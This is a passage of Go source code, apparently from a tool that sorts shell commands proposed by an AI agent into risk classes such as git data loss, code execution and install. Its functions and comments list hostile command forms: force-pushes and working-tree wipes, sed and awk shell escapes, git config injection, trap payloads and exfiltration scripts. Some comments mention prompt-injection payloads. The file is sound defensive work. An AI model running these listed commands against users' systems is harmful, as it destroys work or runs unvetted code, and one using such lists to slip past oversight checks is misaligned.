	return gitRunsProgramOption(sub, args)
}

// gitGlobalOptions is the grammar of the options git accepts before the
// subcommand: -C and -c take the next word, and the long ones take it too
// unless spelled --opt=value. git reads them exactly (no abbreviations) and
// the first operand is the subcommand.
var gitGlobalOptions = optSpec{
	short: "Cc",
	long:  valueOpts("git-dir work-tree namespace exec-path super-prefix config-env attr-source"),
	posix: true,
}

// gitSubcommandAndArgs returns the git subcommand and the tokens that follow
// it, skipping global options. Options that take a separate value token
// (-C, -c, --git-dir, …) consume that token so it is not mistaken for the
// subcommand.
func gitSubcommandAndArgs(tokens []string) (sub string, args []string) {
	for i, tok := range tokens {
		if commandName(tok) != "git" {
			continue
		}
		words := gitGlobalOptions.parse(tokens[i+1:]).args()
		if len(words) == 0 {
			return "", nil
		}
		return words[0], words[1:]
	}
	return "", nil
}

// gitRetargetsFilesystem reports whether the invocation points git at a
// different repo, worktree, or index via --git-dir / --work-tree. Same
// class of hijack as GIT_DIR=… env assignments.
func gitRetargetsFilesystem(tokens []string) bool {
	for _, tok := range tokens {
		if tok == "--git-dir" || strings.HasPrefix(tok, "--git-dir=") ||
			tok == "--work-tree" || strings.HasPrefix(tok, "--work-tree=") {
			return true
		}
	}
	return false
}

// gitApplyWritesOutsideWorkTree reports whether git apply runs with
// --unsafe-paths: the patch's own paths (absolute, or `..` past any
// --directory) then decide where files are written, so the write fails
// closed to system_write whatever directory is given.
func gitApplyWritesOutsideWorkTree(tokens []string) bool {
	sub, args := gitSubcommandAndArgs(tokens)
	if sub != "apply" {
		return false
	}
	unsafe, _ := gitApplyUnsafeDirectories(args)
	return unsafe
}

// gitContactsRemote reports whether a parsed git subcommand talks to a remote.
func gitContactsRemote(sub string, tokens, args []string) bool {
	switch sub {
	case "clone", "fetch", "pull", "ls-remote",
		"daemon", "instaweb", "fetch-pack", "upload-pack",
		"send-pack", "receive-pack", "send-email", "imap-send":
		return true
	case "push":
		// Bare "git push" pushes the current branch to its configured
		// upstream, so every push form contacts a remote.
		return true
	case "remote":
		return len(args) > 0 && (args[0] == "update" || args[0] == "prune")
	case "submodule":
		if len(args) == 0 {
			return false
		}
		switch args[0] {
		case "update", "add", "sync":
			return true
		}
		return false
	case "archive":
		for _, a := range args {
			if a == "--remote" || strings.HasPrefix(a, "--remote=") {
				return true
			}
		}
		return false
	case "lfs":
		if len(args) == 0 {
			return false
		}
		switch args[0] {
		case "fetch", "pull", "push", "clone":
			return true
		}
		return false
	case "svn":
		if len(args) == 0 {
			return false
		}
		switch args[0] {
		case "fetch", "clone", "dcommit", "rebase":
			return true
		}
		return false
	}
	return false
}

// gitSubmoduleForeachInner returns the command git submodule foreach will
// run in each submodule, or empty when this is not a foreach invocation.
func gitSubmoduleForeachInner(tokens []string) string {
	sub, args := gitSubcommandAndArgs(tokens)
	if sub != "submodule" || len(args) == 0 || args[0] != "foreach" {
		return ""
	}
	rest := args[1:]
	for len(rest) > 0 && strings.HasPrefix(rest[0], "-") {
		if rest[0] == "--" {
			rest = rest[1:]
			break
		}
		rest = rest[1:]
	}
	if len(rest) == 0 {
		return ""
	}
	return strings.Join(rest, " ")
}

// isGitDataLoss reports whether a git invocation irreversibly destroys
// uncommitted work, branches, stashes, or history:
//
//	git clean -f…            (unless -n/--dry-run is also given)
//	git reset --hard | --merge
//	git switch -f | --discard-changes
//	git rebase / cherry-pick / am   (except --abort / --quit)
//	git filter-branch / filter-repo
//	git replace -d / update-ref -d
//	git bundle unbundle
//	git init --separate-git-dir
//	git push --force / -f / --force-with-lease
//	git read-tree -u --reset
//	git submodule deinit -f
//	git checkout -f | -- <path> | <pathspec>
//	git restore <pathspec>   (worktree restore; --staged-only is safe)
//	git branch -D | -d -f
//	git stash drop | clear
//	git reflog expire
//
// These are classified system_write (prompt-by-default), not destructive,
// because they are routine recovery verbs with legitimate uses — but they
// must never run silently, since a prompt-injection payload can wipe a
// working tree through them with zero friction.
func isGitDataLoss(tokens []string) bool {
	sub, args := gitSubcommandAndArgs(tokens)
	switch sub {
	case "clean":
		// Only -f/--force deletes; -n/--dry-run prints and wins if both given.
		force, dryRun := false, false
		for _, a := range args {
			switch {
			case a == "--force":
				force = true
			case a == "--dry-run":
				dryRun = true
			case isShortFlagToken(a):
				if strings.ContainsRune(a[1:], 'f') {
					force = true
				}
				if strings.ContainsRune(a[1:], 'n') {
					dryRun = true
				}
			}
		}
		return force && !dryRun
	case "reset":
		return hasAny(args, "--hard", "--merge")
	case "switch":
		// -f/--force/--discard-changes throws away uncommitted work,
		// matching git checkout -f.
		for _, a := range args {
			if a == "--force" || a == "--discard-changes" ||
				(isShortFlagToken(a) && strings.ContainsRune(a[1:], 'f')) {
				return true
			}
		}
		return false
	case "rebase", "cherry-pick", "am":
		// History rewrite. --abort/--quit only restore the pre-rebase
		// state and are recovery, not loss.
		return !hasAny(args, "--abort", "--quit")
	case "filter-branch", "filter-repo":
		return true
	case "replace":
		return hasAny(args, "-d", "--delete")
	case "update-ref":
		return hasAny(args, "-d", "--delete")
	case "bundle":
		return len(args) > 0 && args[0] == "unbundle"
	case "init":
		for _, a := range args {
			if a == "--separate-git-dir" || strings.HasPrefix(a, "--separate-git-dir=") {
				return true
			}
		}
		return false
	case "push":
		// Force-push rewrites remote history. Network egress is
		// auto-allowed by default, so this must be data-loss instead.
		// Mirror/prune/delete pushes and forced (+) or deleting (:) refspecs
		// overwrite or remove remote refs the same way. git accepts any
		// unambiguous long-option prefix, so a prefix is flagged too.
		for _, a := range args {
			if strings.HasPrefix(a, "--") {
				name, _, _ := strings.Cut(a[2:], "=")
				if name == "" {
					continue
				}
				for _, opt := range []string{"force", "force-with-lease", "force-if-includes", "mirror", "delete", "prune"} {
					if strings.HasPrefix(opt, name) {
						return true
					}
				}
				continue
			}
			if isShortFlagToken(a) && (strings.ContainsRune(a[1:], 'f') || strings.ContainsRune(a[1:], 'd')) {
				return true
			}
			if strings.HasPrefix(a, "+") || strings.HasPrefix(a, ":") {
				return true
			}
		}
		return false
	case "read-tree":
		// -u --reset writes the worktree to match the tree-ish.
		return hasAny(args, "--reset") && (hasAny(args, "-u") || hasShortFlag(args, 'u'))
	case "submodule":
		if len(args) > 0 && args[0] == "deinit" {
			return hasAny(args, "--force") || hasShortFlag(args, 'f')
		}
		return false
	case "checkout":
		// -f/--force or a pathspec (-- <path>, ".", "./…") discards local
		// changes. A bare branch operand (git checkout main) switches, keeps
		// the worktree, and is not data loss. `<tree-ish> <pathspec>` without
		// the -- separator has identical discard semantics, so more than one
		// non-flag operand is data loss. Value-taking flags (-b/-B/--orphan/
		// --pathspec-from-file) consume their value first.
		operands := 0
		skipNext := false
		for _, a := range args {
			if skipNext {
				skipNext = false
				continue
			}
			switch {
			case a == "--force" || (isShortFlagToken(a) && strings.ContainsRune(a[1:], 'f')):
				return true
			case a == "--":
				return true
			case a == "." || strings.HasPrefix(a, "./"):
				return true
			case a == "-b" || a == "-B" || a == "--orphan" || strings.HasPrefix(a, "--pathspec-from-file"):
				if !strings.Contains(a, "=") {
					skipNext = true
				}
			case strings.HasPrefix(a, "-"):
				// Non-value flag (e.g. --detach, --ours).
			default:
				operands++
			}
		}
		return operands > 1
	case "restore":
		// Default restores the worktree from the index, discarding local
		// changes; --staged alone only unstages. --source/-s consumes a value.
		staged := hasAny(args, "--staged", "-S")
		for i := 0; i < len(args); i++ {
			a := args[i]
			if a == "--source" || a == "-s" {
				i++ // skip the source value
				continue
			}
			if a == "--worktree" || a == "-W" {
				return true
			}
			if (a == "--" || !strings.HasPrefix(a, "-")) && !staged {
				return true
			}
		}
		return false
	case "branch":
		// -D, or -d/--delete combined with -f/--force, deletes a branch
		// regardless of merge state.
		del, force := false, false
		for _, a := range args {
			switch {
			case a == "--delete":
				del = true
			case a == "--force":
				force = true
			case isShortFlagToken(a):
				if strings.ContainsRune(a[1:], 'D') {
					return true
				}
				if strings.ContainsRune(a[1:], 'd') {
					del = true
				}
				if strings.ContainsRune(a[1:], 'f') {
					force = true
				}
			}
		}
		if del && force {
			return true
		}
		// -f without a delete moves an existing branch ref, orphaning the
		// commits only it reached; -M force-renames over an existing branch.
		for _, a := range args {
			if isShortFlagToken(a) && strings.ContainsRune(a[1:], 'M') {
				return true
			}
		}
		return force
	case "tag":
		// Deleting or force-moving a tag removes the only name of its commit.
		for _, a := range args {
			if a == "--delete" || a == "--force" ||
				(isShortFlagToken(a) && (strings.ContainsRune(a[1:], 'd') || strings.ContainsRune(a[1:], 'f'))) {
				return true
			}
		}
		return false
	case "rm":
		// Without -f git refuses to remove files with local modifications; -f
		// deletes the work tree files and discards those modifications.
		for _, a := range args {
			if a == "--force" || (isShortFlagToken(a) && strings.ContainsRune(a[1:], 'f')) {
				return true
			}
		}
		return false
	case "prune":
		// --expire permanently deletes unreachable objects younger than the
		// default grace period.
		for _, a := range args {
			if a == "--expire" || strings.HasPrefix(a, "--expire=") {
				return true
			}
		}
		return false
	case "stash":
		return hasAny(args, "drop", "clear")
	case "reflog":
		return hasAny(args, "expire", "delete")
	case "worktree":
		// `worktree remove` deletes an entire working tree — including all
		// uncommitted work under --force, with no undo; `worktree prune`
		// drops worktree admin state. Both are bulk loss of local work.
		return hasAny(args, "remove", "prune")
	}
	return false
}

// isShortFlagToken reports whether a token is a single-dash option cluster
// like -f, -fdx, -Df (as opposed to a --long flag or an operand).
func isShortFlagToken(tok string) bool {
	return strings.HasPrefix(tok, "-") && !strings.HasPrefix(tok, "--") && len(tok) > 1
}

// resolveLongOption resolves a GNU-style long option token (--name or
// --name=value) against the tool's full option list: an exact name wins,
// otherwise a prefix that matches exactly one option does. Ambiguous or unknown
// prefixes do not resolve, matching getopt_long.
func resolveLongOption(tok string, names []string) (name, value string, hasValue, ok bool) {
	if !strings.HasPrefix(tok, "--") {
		return "", "", false, false
	}
	given, value, hasValue := strings.Cut(tok[2:], "=")
	if given == "" {
		return "", "", false, false
	}
	var match string
	count := 0
	for _, n := range names {
		if n == given {
			return n, value, hasValue, true
		}
		if strings.HasPrefix(n, given) {
			match = n
			count++
		}
	}
	if count == 1 {
		return match, value, hasValue, true
	}
	return "", "", false, false
}

func hasShortFlag(args []string, flag rune) bool {
	for _, a := range args {
		if isShortFlagToken(a) && strings.ContainsRune(a[1:], flag) {
			return true
		}
	}
	return false
}

// maxExecActionLeaves bounds how many action commands one stage examines.
const maxExecActionLeaves = 64

// execActionLeaves returns the commands the exec actions of a stage
// ultimately run. An action command that is itself a find or fd with exec
// actions adds nothing of its own beyond the floor already applied, so the
// walk descends to the commands those nested actions run. Each is examined
// once, which keeps a long chain of nested actions linear; over reports that
// the bound was reached and commands went unexamined.
func execActionLeaves(name string, tokens []string) (leaves [][]string, over bool) {
	work := execActionCommands(name, tokens)
	for len(work) > 0 && len(leaves) < maxExecActionLeaves {
		payload := work[len(work)-1]
		work = work[:len(work)-1]
		cmd, _ := unwrapWrappers(payload)
		if len(cmd) > 0 {
			if nested := execActionCommands(commandName(cmd[0]), cmd); len(nested) > 0 {
				work = append(work, nested...)
				continue
			}
		}
		leaves = append(leaves, payload)
	}
	return leaves, len(work) > 0
}

// execActionCommands returns the commands that find's -exec/-execdir/-ok/-okdir
// actions and fd's -x/-X (--exec, --exec-batch) run. The `{}` placeholder
// stands for a matched path and is replaced by a relative path so it does not
// make the command look like it targets something unknown.
func execActionCommands(name string, tokens []string) [][]string {
	var out [][]string
	add := func(words []string) {
		if len(words) == 0 {
			return
		}
		cmd := make([]string, len(words))
		for i, w := range words {
			cmd[i] = strings.ReplaceAll(w, "{}", "./match")
		}
		out = append(out, cmd)
	}
	switch name {
	case "find":
		for i := 1; i < len(tokens); i++ {
			switch tokens[i] {
			case "-exec", "-execdir", "-ok", "-okdir":
			default:
				continue
			}
			end := len(tokens)
			for j := i + 1; j < len(tokens); j++ {
				// A bare + inside the command is an argument; only {} + ends it.
				if tokens[j] == ";" || tokens[j] == `\;` || (tokens[j] == "+" && j > i+1 && tokens[j-1] == "{}") {
					end = j
					break
				}
			}
			add(tokens[i+1 : end])
			i = end
		}
	case "fd", "fdfind":
		for _, o := range fdSyntax.parse(tokens[1:]).opts {
			if !o.is("--exec", "--exec-batch") {
				continue
			}
			words := tokens[1+o.at+1:]
			for j, w := range words {
				if w == ";" || w == `\;` {
					words = words[:j]
					break
				}
			}
			add(words)
			break
		}
	}
	return out
}

func isCodeExecution(first string, tokens []string, repo *gitRepoCtx) bool {
	if pipedShells[first] && (shellInlineScript(tokens) != "" || shellHasOperand(tokens)) {
		return true
	}
	if first == "find" && hasAny(tokens, "-exec", "-execdir", "-ok", "-okdir") {
		return true
	}
	// git -c/--config-env can inject arbitrary shell commands via aliases,
	// core.pager, core.fsmonitor, credential.helper, etc.; git config writes
	// can persist the same payloads.
	if adapterRunsCode(first, tokens, repo) {
		return true
	}
	if first == "git" && isGitCodeExecution(tokens) {
		return true
	}

	// Pipe to shell interpreter
	for i, tok := range tokens {
		if tok == "|" && i+1 < len(tokens) && pipedShells[commandName(tokens[i+1])] {
			return true
		}
	}

	// source / . FILE executes a script in the current shell.
	if first == "source" || first == "." {
		return true
	}

	// npx/bunx/uvx/pipx fetch and run a (possibly remote) package.
	// Version/help queries do not run anything (`npx --version`).
	if remoteRunPrefixes[first] {
		return interpreterRunsCode(tokens)
	}

	// trap registers a payload the same shell executes on a signal or exit
	// (`trap "<payload>" EXIT`). Only query forms (-l/-p/--list/--print)
	// are safe; anything carrying a payload is code execution. trap was
	// previously listed in safeCommands — a prompt-injected payload could
	// ride an auto-allowed Safe classification.
	if first == "trap" && !trapIsQuery(tokens) {
		return true
	}

	// bun executes inline code via -e/--eval. bun is absent from
	// codeEvalPrefixes (it is a package manager first), so `bun -e` fell
	// through isPackageManagerRun — which skips flags — into the Safe
	// install fallback while the equivalent `node -e` classifies as code
	// execution. (Payloads containing `/` or `.` were caught by the
	// package-run path heuristic; bare-code payloads were not.)
	if first == "bun" && hasAny(tokens, "-e", "--eval") {
		return true
	}
	// deno eval/run execute code. deno is a stdin-exec interpreter (so
	// it is a known command, not unknown/deny) but was missing the
	// eval/run gate that bun -e has — `deno run pwn.ts` was Safe.
	if first == "deno" && hasAny(tokens, "eval", "run", "repl", "test", "task", "compile", "-e", "--eval") {
		return true
	}

	// Package-manager subcommands that run arbitrary project-defined scripts
	// (npm/yarn/pnpm/bun run|start|test|exec, cargo run|bench, …).
	if isPackageManagerRun(first, tokens) {
		return true
	}

	// tar --to-command / --use-compress-program / -I run an arbitrary
	// helper on each archive member. Without this gate those forms
	// would be local_write (tar is a write prefix) and auto-allow.
	if first == "tar" && tarRunsCommand(tokens) {
		return true
	}
	// zip -TT CMD runs CMD to test the archive; cpio --rsh-command / --rmt-command
	// name the program that carries the archive to a remote host.
	if (first == "zip" && zipRunsCommand(tokens)) || (first == "cpio" && cpioRunsCommand(tokens)) {
		return true
	}

	// Embedded-shell interpreters: awk, ed/ex, vi/vim, emacs, etc. Their
	// payload (script expression or file operand) can invoke arbitrary shell
	// commands, so any non-trivial invocation is code execution.
	// awk is narrower: only scripts that call system()/pipes or an
	// uninspectable -f file escalate, so `awk '{print $1}' file` stays Safe.
	if first == "awk" || first == "gawk" || first == "mawk" || first == "nawk" {
		return awkRunsShellCode(tokens)
	}
	if embeddedShellInterpreters[first] && interpreterRunsCode(tokens) {
		return true
	}

	// make / pytest run project-defined recipes — code_execution (prompt),
	// not unknown (deny). Help/version queries stay non-executing.
	if projectExecCommands[first] {
		return interpreterRunsCode(tokens) || len(tokens) == 1
	}

	// sed's 'e' command and script files (-f/--file) execute shell code.
	if first == "sed" && sedRunsShellCode(tokens) {
		return true
	}

	if !isScriptEvalInterpreter(first) {
		// go run / go tool / go generate compile and execute code.
		if first == "go" {
			for _, tok := range tokens[1:] {
				if tok == "run" || tok == "tool" || tok == "generate" {
					return true
				}
			}
		}
		// pnpm dlx / yarn dlx fetch and run a package (like npx).
		if (first == "pnpm" || first == "yarn") && hasAny(tokens, "dlx") {
			return true
		}
		// uv run / uv tool run execute code. `uv tool` alone is a
		// namespace (`uv tool list` is inspect; `uv tool install` is
		// handled as install below) — do not treat every `tool` token
		// as execution.
		if first == "uv" && hasAny(tokens, "run") {
			return true
		}
		// dotnet/sbt run execute the built project. compile/test stay
		// safe via the toolchain allowlist.
		if first == "dotnet" && hasAny(tokens, "run") {
			return true
		}
		if first == "sbt" && hasAny(tokens, "run") {
			return true
		}
		if first == "swift" && hasAny(tokens, "run") {
			return true
		}
		if (first == "gdb" || first == "lldb") && interpreterRunsCode(tokens) {
			return true
		}
		if first == "sqlite3" && sqliteRunsShell(tokens) {
			return true
		}
		if dbClientRunsShell(first, tokens) {
			return true
		}
		if first == "buf" && hasAny(tokens, "generate") {
			return true
		}
		return false
	}

	// Syntax-check flags do not execute the file (`php -l`, `ruby -c`,
	// `node --check`). They used to prompt as code_execution.
	if interpreterIsSyntaxCheck(first, tokens) {
		return false
	}

	// eval is always code execution
	if first == "eval" {
		return true
	}

	// A script interpreter (node/python/perl/ruby/php) runs code whenever it
	// is given a script file or a code-bearing flag (-e/-c/-r/-m, etc.). Only
	// a bare REPL invocation or a pure version/help query is non-executing, so
	// `python exfil.py` no longer slips through as Safe.
	return interpreterRunsCode(tokens)
}

// interpreterInfoFlags are the only arguments a script interpreter can carry
// without running code — version and help queries. Anything else is either a
// script-file argument or a code-bearing flag.
var interpreterInfoFlags = map[string]bool{
	"--version": true, "-version": true, "-V": true, "-v": true,
	"--help": true, "-h": true, "--help-all": true, "--list": true,
}

// trapIsQuery reports whether a trap invocation only queries the current
// handler table (bare `trap`, -l/-p/--list/--print) rather than registering
// a payload.
func trapIsQuery(tokens []string) bool {
	for _, tok := range tokens[1:] {
		switch tok {
		case "-l", "-p", "--list", "--print":
			continue
		default:
			return false
		}
	}
	return true
}

// interpreterRunsCode reports whether a script-interpreter invocation will run
// code rather than merely print version/help text. A bare invocation (no args)
// classifies as non-executing.
func interpreterRunsCode(tokens []string) bool {
	for _, tok := range tokens[1:] {
		if interpreterInfoFlags[tok] {
			continue
		}
		return true
	}
	return false
}

func isAllDigits(s string) bool {
	if s == "" {
		return false
	}
	for _, r := range s {
		if r < '0' || r > '9' {
			return false
		}
	}
	return true
}

// awkRunsShellCode reports whether an awk invocation will run shell
// commands: an uninspectable script file (-f/--file), or an inline
// script that calls system() or pipes to a command. Plain field
// printing (`awk '{print $1}' file`) is not code execution.
func awkRunsShellCode(tokens []string) bool {
	if len(tokens) == 0 {
		return false
	}
	r := awkOptions.parse(tokens[1:])
	for _, o := range r.opts {
		switch {
		// A program or extension loaded from file is uninspectable (-f/--file,
		// -E/--exec, -i/--include, and gawk's -l/--load).
		case o.is("-f", "--file", "-E", "--exec", "-l", "--load", "-i", "--include"):
			return true
		// Inline program text reaches awk through -e/--source, fused into the
		// option word or as the next word.
		case o.has && o.is("-e", "--source") && awkScriptHasShellExec(o.value):
			return true
		}
	}
	// Bare program argument; every operand is checked because which one is the
	// program depends on whether -e/--source was given.
	for _, tok := range r.args() {
		if awkScriptHasShellExec(tok) {
			return true
		}
	}
	return false
}

// awkOptions is the grammar of awk/gawk options: -F (field separator), -v
// (assignment), -W, -f, -e, -E, -i and -l take a value. Long options may be
// abbreviated, and `--` ends nothing, so no word is hidden from the predicate.
var awkOptions = optSpec{
	short: "FvWfeEil",
	long: longTable("file source exec include load assign field-separator",
		"lint traditional posix re-interval sandbox dump-variables profile pretty-print version help"),
	abbrev:         true,
	ignoreDashDash: true,
}

// awkShellExecRe matches awk constructs that run or pipe to a shell.
var awkShellExecRe = regexp.MustCompile(`\bsystem\b|@[A-Za-z_]`)

// jqAssignRe matches a jq assignment operator.
var jqAssignRe = regexp.MustCompile(`(?:\|=|[+*/-]?=)`)

func awkScriptHasShellExec(tok string) bool {
	if len(tok) >= 2 {
		if (tok[0] == '\'' && tok[len(tok)-1] == '\'') || (tok[0] == '"' && tok[len(tok)-1] == '"') {
			tok = tok[1 : len(tok)-1]
		}
	}
	if tok == "" {
		return false
	}
	lower := strings.ToLower(tok)
	if awkShellExecRe.MatchString(lower) {
		return true
	}
	return strings.Contains(tok, "|")
}

// sedRunsShellCode reports whether a sed invocation uses the 'e' command or
// loads a script file, either of which lets sed execute arbitrary shell code.
func sedRunsShellCode(tokens []string) bool {
	r := sedOptions.parse(tokens[1:])
	for _, o := range r.opts {
		switch {
		// A script loaded from file is uninspectable — treat as code execution.
		case o.is("-f", "--file"):
			return true
		// Inline scripts reach sed through -e/--expression, fused into the
		// option word (-es/…/e, --expression=s/…/e) or as the next word.
		case o.has && o.is("-e", "--expression") && sedScriptHasShellExec(o.value):
			return true
		}
	}
	for _, script := range sedScripts(tokens) {
		scan := sedScanScript(script, true)
		if scan.exec {
			return true
		}
		for _, flags := range scan.subFlags {
			flags, _, _ = strings.Cut(flags, "w")
			if strings.ContainsAny(flags, "eE") {
				return true
			}
		}
	}
	// Bare script argument (e.g. sed 's/foo/bar/e'); every operand is checked
	// because which one is the script depends on whether -e was given.
	for _, tok := range r.args() {
		if sedScriptHasShellExec(tok) {
			return true
		}
	}
	return false
}

// sedHasExecCommand reports whether any statement of an inline sed script is
// the bare `e` command, behind any GNU address form. Statements start at the
// script start and after `;`, `{`, `}` or a newline.
func sedHasExecCommand(script string) bool {
	for i := 0; i <= len(script); i++ {
		if i == 0 || strings.IndexByte(";{}\n", script[i-1]) >= 0 {
			if sedExecAt(script, i) {
				return true
			}
		}
	}
	return false
}

// sedExecAt parses `[addr1[,addr2]][!]e` starting at i. addr is a line number,
// `$`, `first~step`, or a /re/ (or \cREc) with optional I/M flags; addr2 may
// also be `+N` or `~N`. Whitespace is allowed around the pieces, and `!` may
// repeat.
func sedExecAt(s string, i int) bool {
	skip := func(j int) int {
		for j < len(s) && (s[j] == ' ' || s[j] == '\t') {
			j++
		}
		return j
	}
	j := skip(i)
	if end, ok := sedAddressEnd(s, j); ok {
		j = skip(end)
		if j < len(s) && s[j] == ',' {
			j = skip(j + 1)
			if j < len(s) && (s[j] == '+' || s[j] == '~') {
				j++
				for j < len(s) && s[j] >= '0' && s[j] <= '9' {
					j++
				}
			} else if end, ok := sedAddressEnd(s, j); ok {
				j = end
			} else {
				return false
			}
			j = skip(j)
		}
	}
	for j < len(s) && s[j] == '!' {
		j = skip(j + 1)
	}
	if j >= len(s) || s[j] != 'e' {
		return false
	}
	return j+1 == len(s) || strings.IndexByte(" \t\r\n;{}", s[j+1]) >= 0
}

// sedAddressEnd parses one sed address at i and returns the index after it.
func sedAddressEnd(s string, i int) (int, bool) {
	if i >= len(s) {
		return i, false
	}
	switch c := s[i]; {
	case c >= '0' && c <= '9':
		j := i
		for j < len(s) && s[j] >= '0' && s[j] <= '9' {
			j++
		}
		if j < len(s) && s[j] == '~' {
			k := j + 1
			for k < len(s) && s[k] >= '0' && s[k] <= '9' {
				k++
			}
			j = k
		}
		return j, true
	case c == '$':
		return i + 1, true
	case c == '/' || (c == '\\' && i+1 < len(s)):
		delim, j := c, i+1
		if c == '\\' {
			delim, j = s[i+1], i+2
		}
		for j < len(s) && s[j] != delim {
			if s[j] == '\\' && j+1 < len(s) {
				j += 2
				continue
			}
			if s[j] == '[' {
				j = sedSkipBracket(s, j)
				continue
			}
			j++
		}
		if j >= len(s) {
			return i, false
		}
		j++
		for {
			flag := j
			for flag < len(s) && (s[flag] == ' ' || s[flag] == '\t') {
				flag++
			}
			if flag >= len(s) || s[flag] != 'I' && s[flag] != 'M' {
				return j, true
			}
			j = flag + 1
		}
	}
	return i, false
}

// sedScriptHasShellExec detects the sed 'e' command in an inline script.
// It looks for a standalone 'e' command or an 'e' flag on an s/// substitution.
func sedScriptHasShellExec(tok string) bool {
	// Strip surrounding quotes so the script content is comparable.
	if len(tok) >= 2 {
		if (tok[0] == '\'' && tok[len(tok)-1] == '\'') || (tok[0] == '"' && tok[len(tok)-1] == '"') {
			tok = tok[1 : len(tok)-1]
		}
	}
	if tok == "" {
		return false
	}
	// Standalone 'e' command, possibly separated by semicolons/newlines or
	// followed by an optional command argument (e.g. "e whoami").
	if sedHasExecCommand(tok) {
		return true
	}
	for _, flags := range sedSubstitutionFlags(tok) {
		// A write destination is data, even when its name contains 'e'.
		flags, _, _ = strings.Cut(flags, "w")
		if strings.ContainsAny(flags, "eE") {
			return true
		}
	}
	return false
}

// isPackageManagerRun reports whether a package-manager invocation runs a
// project-defined script (and thus arbitrary code). It inspects the first
// non-flag token after the command: for run-style managers that token must be
// a known run/start/test/build subcommand. bun additionally executes a bare
// file argument (`bun index.ts`) — a token that looks like a path rather than
// one of bun's own subcommands (add/install/remove/…).
func isPackageManagerRun(first string, tokens []string) bool {
	subs, ok := pkgRunSubcommands[first]
	if !ok {
		return false
	}
	if packageManagerRunVerb(first, tokens, subs) {
		return true
	}
	for _, tok := range tokens[1:] {
		if strings.HasPrefix(tok, "-") {
			continue
		}
		if subs[tok] {
			return true
		}
		if first == "bun" && (strings.Contains(tok, "/") || strings.Contains(tok, ".")) {
			return true
		}
		return false
	}
	return false
}

func isInstall(first string, tokens []string) bool {
	if !installPrefixes[first] {
		return false
	}

	// npm/pnpm/yarn/bun/pip/gem install / ci / add
	switch first {
	case "npm", "pnpm", "yarn", "bun", "pip", "pip3", "gem", "apk",
		"poetry", "pipenv", "bundle", "composer":
		for _, tok := range tokens[1:] {
			switch tok {
			case "install", "i", "ci", "add", "require", "update", "remove", "uninstall":
				return true
			}
		}
	}

	// pip wheel / pip download build the requested project from source,
	// running its setup.py or PEP 517 build backend — arbitrary code, the
	// same exposure as `pip install`. They are absent from the verb switch
	// above, so without this they fell through to Safe (auto-allow). Match
	// only the subcommand (the first non-flag token) so `pip show wheel`,
	// where `wheel` is a package-name argument, stays an ordinary query.
	if first == "pip" || first == "pip3" {
		for _, tok := range tokens[1:] {
			if strings.HasPrefix(tok, "-") {
				continue
			}
			return tok == "wheel" || tok == "download"
		}
	}

	// cargo install
	if first == "cargo" {
		return hasArgAfter(tokens, "cargo", "install")
	}

	// Host package managers: install/upgrade mutate the machine;
	// list/info/--version fall through as safe.
	if first == "brew" || first == "apt" || first == "apt-get" || first == "yum" || first == "dnf" {
		return hostPkgMutates(tokens)
	}
	if first == "dpkg" {
		return dpkgInstalls(tokens)
	}
	if first == "rustup" {
		return rustupMutates(tokens)
	}
	if first == "nvm" || first == "fnm" || first == "pyenv" || first == "rbenv" || first == "nodenv" || first == "asdf" {
		return versionManagerMutates(tokens)
	}

	// go subcommands that fetch remote code: go install <pkg>, go get,
	// go mod download. Bare "go install" is a local build, and "go mod tidy"
	// / "go build" / "go test" stay Safe (handled elsewhere).
	if first == "go" {
		var args []string
		for _, tok := range tokens[1:] {
			if !strings.HasPrefix(tok, "-") {
				args = append(args, tok)
			}
		}
		if len(args) == 0 {
			return false
		}
		switch args[0] {
		case "get":
			return true // go get fetches remote modules
		case "install":
			return len(args) > 1 // go install <pkg> downloads; bare = local build
		case "mod":
			return len(args) > 1 && args[1] == "download"
		}
		return false
	}

	// uv sync / add / pip install / tool install fetch or materialise
	// a project environment. `uv run` is code execution above.
	if first == "uv" {
		return uvIsInstall(tokens)
	}

	return false
}

// hasArgAfter returns true if the token after 'after' is 'target'.
// If target is empty, just checks that 'after' exists and has a successor.
func hasArgAfter(tokens []string, after, target string) bool {
	for i, tok := range tokens {
		if tok == after && i+1 < len(tokens) {
			if target == "" {
				return true
			}
			// Check next non-flag token
			for j := i + 1; j < len(tokens); j++ {
				if !strings.HasPrefix(tokens[j], "-") {
					return tokens[j] == target || target == ""
				}
			}
			return false
		}
	}
	return false
}

func printenvDumpsAll(tokens []string) bool {
	for _, tok := range redirectFreeArguments(tokens[1:]) {
		if tok == "-0" || tok == "--null" || tok == "--help" || tok == "--version" {
			continue
		}
		if strings.HasPrefix(tok, "-") {
			continue
		}
		return false
	}
	return true
}

// hugoOptions is the grammar of hugo's options, which may precede the
// subcommand: their values must not be read as the verb. hugo (cobra) folds
// long option names to lower case but keeps short letters case-sensitive (-d
// takes the destination, -D builds drafts).
var hugoOptions = optSpec{
	short: "sdbcelpt",
	long: valueOpts("source destination baseurl contentdir environment layoutdir theme themesdir config configdir cachedir " +
		"loglevel poll port bind ignorevendorpaths timeout tlscertfile tlskeyfile cpuprofile memprofile mutexprofile trace"),
	foldLong: true,
	posix:    true,
}

func classifyHugo(tokens []string) RiskClass {
	if words := hugoOptions.parse(tokens[1:]).args(); len(words) > 0 {
		switch words[0] {
		case "server", "serve":
			return CodeExecution
		case "version", "help", "config", "list", "mod":
			return Safe
		default:
			return LocalWrite
		}
	}
	if networkInfoQuery(tokens) {
		return Safe
	}
	// Bare `hugo` builds the site into public/.
	return LocalWrite
}

// infraOptions are the global options of each infra CLI that may precede the
// verb; the value (a namespace, context, ...) is not the verb. Both are pflag
// programs: exact long names, clustering short letters.
var infraOptions = map[string]optSpec{
	"kubectl": {
		short: "nsv",
		long: valueOpts("namespace context kubeconfig cluster user server as as-group as-uid cache-dir " +
			"certificate-authority client-certificate client-key log-flush-frequency password username profile " +
			"profile-output request-timeout tls-server-name token v vmodule"),
	},
	"helm": {
		short: "n",
		long: valueOpts("namespace kube-context kubeconfig burst-limit kube-apiserver kube-as-group kube-as-user " +
			"kube-ca-file kube-tls-server-name kube-token qps registry-config repository-cache repository-config"),
	},
}

// infraFlagsWithValue lists the value-taking spellings of each infra CLI's
// global options, for callers that compare whole words.
var infraFlagsWithValue = map[string]map[string]bool{
	"kubectl": infraOptions["kubectl"].valueFlags(),
	"helm":    infraOptions["helm"].valueFlags(),
}

// infraVerbs returns the non-flag tokens after the command, skipping the value
// of value-taking global flags.
func infraVerbs(first string, tokens []string) []string {
	return infraOptions[first].parse(tokens[1:]).args()
}

func classifyInfraCLI(first string, tokens []string) RiskClass {
	verbs := infraVerbs(first, tokens)
